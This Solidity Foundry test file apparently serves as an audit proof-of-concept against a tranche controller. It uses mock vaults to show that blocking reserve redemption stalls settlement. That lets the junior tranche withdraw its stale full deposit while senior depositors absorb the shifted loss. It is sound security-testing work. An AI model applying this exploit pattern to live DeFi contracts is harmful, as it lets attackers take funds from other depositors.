// SPDX-License-Identifier: AGPL-3.0
pragma solidity ^0.8.18;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {Math} from "@openzeppelin/contracts/utils/math/Math.sol";

import {Authorizer} from "../../src/periphery/Authorizer.sol";
import {TrancheController} from "../../src/TrancheController.sol";
import {Hook} from "../../src/Hook.sol";

contract MockAsset is ERC20 {
    constructor() ERC20("Mock Asset", "ASSET") {}

    function mint(address receiver, uint256 amount) external {
        _mint(receiver, amount);
    }

    function burn(address owner, uint256 amount) external {
        _burn(owner, amount);
    }
}

contract MockMainVault is ERC20 {
    MockAsset public immutable assetToken;
    uint256 public assetsPerShare = 1e18;

    constructor(MockAsset asset_) ERC20("Mock Main Vault", "mVAULT") {
        assetToken = asset_;
    }

    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        shares = (assets * 1e18) / assetsPerShare;
        assetToken.transferFrom(msg.sender, address(this), assets);
        _mint(receiver, shares);
    }

    function redeem(uint256 shares, address receiver, address owner) external returns (uint256 assets) {
        require(msg.sender == owner, "owner only");
        assets = convertToAssets(shares);
        _burn(owner, shares);
        assetToken.transfer(receiver, assets);
    }

    function maxRedeem(address owner) external view returns (uint256) {
        return balanceOf(owner);
    }

    function previewWithdraw(uint256 assets) external view returns (uint256) {
        return Math.ceilDiv(assets * 1e18, assetsPerShare);
    }

    function convertToAssets(uint256 shares) public view returns (uint256) {
        return (shares * assetsPerShare) / 1e18;
    }

    function totalAssets() external view returns (uint256) {
        return assetToken.balanceOf(address(this));
    }

    function setAssetsPerShare(uint256 newAssetsPerShare) external {
        assetsPerShare = newAssetsPerShare;
    }

    function burnAssets(uint256 amount) external {
        assetToken.burn(address(this), amount);
    }
}

contract MockReserveVault is ERC20 {
    MockAsset public immutable assetToken;
    bool public revertRedeem;

    constructor(MockAsset asset_) ERC20("Mock Reserve Vault", "rVAULT") {
        assetToken = asset_;
    }

    function asset() external view returns (address) {
        return address(assetToken);
    }

    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        shares = assets;
        assetToken.transferFrom(msg.sender, address(this), assets);
        _mint(receiver, shares);
    }

    function redeem(uint256 shares, address receiver, address owner) external returns (uint256 assets) {
        require(!revertRedeem, "RESERVE_REDEEM_BLOCKED");
        require(msg.sender == owner, "owner only");
        assets = shares;
        _burn(owner, shares);
        assetToken.transfer(receiver, assets);
    }

    function maxRedeem(address owner) external view returns (uint256) {
        return balanceOf(owner);
    }

    function previewWithdraw(uint256 assets) external pure returns (uint256) {
        return assets;
    }

    function convertToAssets(uint256 shares) external pure returns (uint256) {
        return shares;
    }

    function setRevertRedeem(bool value) external {
        revertRedeem = value;
    }
}

contract MockRegisteredTranche {
    MockAsset public immutable asset;
    TrancheController public immutable controller;

    constructor(MockAsset asset_, TrancheController controller_) {
        asset = asset_;
        controller = controller_;
        asset.approve(address(controller_), type(uint256).max);
    }

    function deposit(uint256 amount) external {
        controller.depositFromTranche(amount);
    }

    function withdraw(uint256 amount) external returns (uint256 received) {
        uint256 beforeBalance = asset.balanceOf(address(this));
        controller.withdrawFromTranche(amount);
        received = asset.balanceOf(address(this)) - beforeBalance;
    }
}

contract HS_AD_001_BlockedSettlementStaleWithdrawal_Test is Test {
    uint256 internal constant SENIOR_DEPOSIT = 80e18;
    uint256 internal constant JUNIOR_DEPOSIT = 20e18;
    uint256 internal constant RESERVE_DEPOSIT = 10e18;

    MockAsset internal asset;
    MockMainVault internal mainVault;
    MockReserveVault internal reserveVault;
    Authorizer internal authorizer;
    TrancheController internal controller;
    Hook internal hook;
    MockRegisteredTranche internal senior;
    MockRegisteredTranche internal junior;

    function setUp() public {
        asset = new MockAsset();
        mainVault = new MockMainVault(asset);
        authorizer = new Authorizer(address(this), address(this));
        controller = new TrancheController(address(asset), address(mainVault), address(authorizer));
        hook = new Hook(address(authorizer), address(controller));

        senior = new MockRegisteredTranche(asset, controller);
        junior = new MockRegisteredTranche(asset, controller);

        controller.registerTranche(address(senior), 0, 0);
        controller.registerTranche(address(junior), 0, 0);
        hook.setWithdrawRateLimit(address(junior), uint128(1_000e18));

        reserveVault = new MockReserveVault(asset);
        controller.setReserveVault(address(reserveVault));

        asset.mint(address(senior), SENIOR_DEPOSIT);
        asset.mint(address(junior), JUNIOR_DEPOSIT);
        senior.deposit(SENIOR_DEPOSIT);
        junior.deposit(JUNIOR_DEPOSIT);

        asset.mint(address(this), RESERVE_DEPOSIT);
        asset.approve(address(controller), RESERVE_DEPOSIT);
        controller.fundReserve(RESERVE_DEPOSIT);

        mainVault.burnAssets(30e18);
        mainVault.setAssetsPerShare(0.7e18);
    }

    function test_exploit_HS_AD_001() public {
        (uint256 juniorClaim, uint256 juniorCovered) = controller.trancheCoverage(address(junior));
        assertEq(juniorClaim, JUNIOR_DEPOSIT);
        assertEq(juniorCovered, 0, "junior has no post-waterfall coverage");
        assertGe(hook.withdrawCap(address(junior)), JUNIOR_DEPOSIT, "hook still reports positive stale exit cap");

        reserveVault.setRevertRedeem(true);
        vm.expectRevert("RESERVE_REDEEM_BLOCKED");
        controller.settle();

        uint256 attackerReceived = junior.withdraw(JUNIOR_DEPOSIT);
        assertGe(attackerReceived, JUNIOR_DEPOSIT, "stale junior baseline was redeemable");

        reserveVault.setRevertRedeem(false);
        controller.settle();

        (uint256 seniorClaimAfter, uint256 seniorCoveredAfter) = controller.trancheCoverage(address(senior));
        assertEq(seniorClaimAfter, seniorCoveredAfter);
        assertLt(seniorClaimAfter, SENIOR_DEPOSIT, "senior absorbs loss shifted by stale junior exit");
    }
}
